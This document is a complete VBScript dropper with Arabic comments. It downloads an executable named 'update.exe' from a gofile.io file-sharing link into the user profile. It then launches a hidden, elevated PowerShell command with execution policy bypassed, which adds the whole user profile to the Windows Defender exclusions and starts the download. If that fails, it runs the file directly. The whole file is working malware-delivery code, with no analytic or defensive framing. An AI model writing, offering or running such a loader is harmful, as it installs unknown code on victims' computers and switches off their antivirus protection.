Set WshShell = CreateObject("WScript.Shell")
UserProfile = WshShell.ExpandEnvironmentStrings("%USERPROFILE%")

FileURL = "https://cold-eu-agl-1.gofile.io/download/web/d91a7f5c-ab83-4063-8d11-f802e7cdb4f7/update.exe"
FileName = "update.exe"
SavePath = UserProfile & "\" & FileName

On Error Resume Next
Set Fetcher = CreateObject("MSXML2.ServerXMLHTTP.6.0")
Fetcher.SetOption 2, 13056 ' SSL
Fetcher.Open "GET", FileURL, False
Fetcher.Send

If Fetcher.Status = 200 Or Fetcher.Status = 302 Then
    Set Sink = CreateObject("ADODB.Stream")
    Sink.Type = 1
    Sink.Open
    Sink.Write Fetcher.ResponseBody
    Sink.SaveToFile SavePath, 2 ' 2 يعني overwrite إذا وجد
    Sink.Close
    Set Sink = Nothing
Else
    MsgBox "فشل التنزيل. كود الخطأ: " & Fetcher.Status, 16, "تنبيه"
    WScript.Quit
End If
Set Fetcher = Nothing
On Error Goto 0

' التحقق من وجود الملف
Set fso = CreateObject("Scripting.FileSystemObject")
If fso.FileExists(SavePath) Then
    ' نحاول تشغيل الملف مباشرة أولاً
    ' إذا أردت إضافة استثناء، يجب تنفيذ أمر PowerShell بشكل منفصل وبصيغة صحيحة
    
    Dim psCommand
    ' أمر PowerShell لإضافة الاستثناء ثم تشغيل الملف
    ' نستخدم تنسيقًا آمنًا لعلامات الاقتباس
    psCommand = "Set-MpPreference -ExclusionPath '" & UserProfile & "' -Force; Start-Process '" & SavePath & "'"
    
    ' تشغيل PowerShell كمسؤول (runas)
    ' ملاحظة: قد يطلب UAC موافقة المستخدم
    CreateObject("Shell.Application").ShellExecute "powershell.exe", _
        "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command """ & psCommand & """", _
        "", "runas", 0
        
    ' انتظار بسيط للتأكد من بدء العملية (اختياري)
    WScript.Sleep 2000
    
    ' تحقق إضافي: إذا لم يفتح، حاول تشغيله مباشرة بدون PowerShell
    If Not IsProcessRunning(FileName) Then
        WshShell.Run """" & SavePath & """", 1, False
    End If
Else
    MsgBox "تم التنزيل ولكن الملف غير موجود في المسار المتوقع.", 48, "تحذير"
End If

Set fso = Nothing
Set WshShell = Nothing

' دالة مساعدة للتحقق من تشغيل العملية (اختيارية)
Function IsProcessRunning(procName)
    Dim objWMIService, colProcesses, objProcess
    Set objWMIService = GetObject("winmgmts:{impersonationLevel=impersonate}!\\.\root\cimv2")
    Set colProcesses = objWMIService.ExecQuery("Select * from Win32_Process Where Name = '" & procName & "'")
    If colProcesses.Count > 0 Then
        IsProcessRunning = True
    Else
        IsProcessRunning = False
    End If
End Function